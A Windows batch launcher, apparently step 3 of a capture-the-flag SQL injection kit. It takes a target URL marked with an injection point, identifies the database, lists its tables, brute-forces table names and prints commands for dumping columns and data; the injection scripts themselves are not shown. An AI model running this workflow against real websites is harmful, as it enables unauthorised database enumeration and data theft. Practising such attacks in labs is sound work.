@echo off
setlocal

rem Keep python output UTF-8 even when it is redirected or piped,
rem otherwise Chinese text turns into mojibake or raises UnicodeEncodeError.
set "PYTHONIOENCODING=utf-8"
set "PYTHONUTF8=1"
cd /d "%~dp0"

echo ============================================================
echo   STEP 3 - WHEN THE TABLE IS NOT NAMED flag
echo ============================================================
echo.
echo Run this only after STEP 2 passed its self check.
echo Read-only, fewer requests than extracting the flag.
echo.

where python >nul 2>&1
if errorlevel 1 goto nopython
if not exist "run_extract.py" goto nofiles

set "TARGET_URL=%~1"
if not "%TARGET_URL%"=="" goto haveinput

echo Paste the target URL, or press Enter to reuse the last diagnosis URL.
echo   example: http://site/login?username=*^&password=111
echo.
set /p TARGET_URL="URL: "

:haveinput
rem chcp must come after set /p, otherwise set /p reads empty on redirected stdin.
chcp 65001 >nul 2>&1

echo.
echo ------------------------------------------------------------
echo [1/3] Which database are we in
echo ------------------------------------------------------------
python run_extract.py --url "%TARGET_URL%" --what database

echo.
echo ------------------------------------------------------------
echo [2/3] List every table in this database
echo ------------------------------------------------------------
python run_extract.py --url "%TARGET_URL%" --what tables

echo.
echo ------------------------------------------------------------
echo [3/3] Brute force table names from a built-in dictionary
echo ------------------------------------------------------------
python brute_tables.py --url "%TARGET_URL%" --what table --delay 0.1

echo.
echo ============================================================
echo Next steps - replace TABLE and COLUMN with the real names:
echo.
echo   python run_extract.py --url "%TARGET_URL%" --columns TABLE
echo   python run_extract.py --url "%TARGET_URL%" --table TABLE --column COLUMN
echo.
echo More details in TABLE_NAMES.md
echo ============================================================
pause
exit /b 0

:nopython
echo [x] python not found. Install Python 3.6 or newer, tick Add to PATH.
echo.
pause
exit /b 1

:nofiles
echo [x] run_extract.py is missing. Keep all files of this folder together.
echo.
pause
exit /b 1
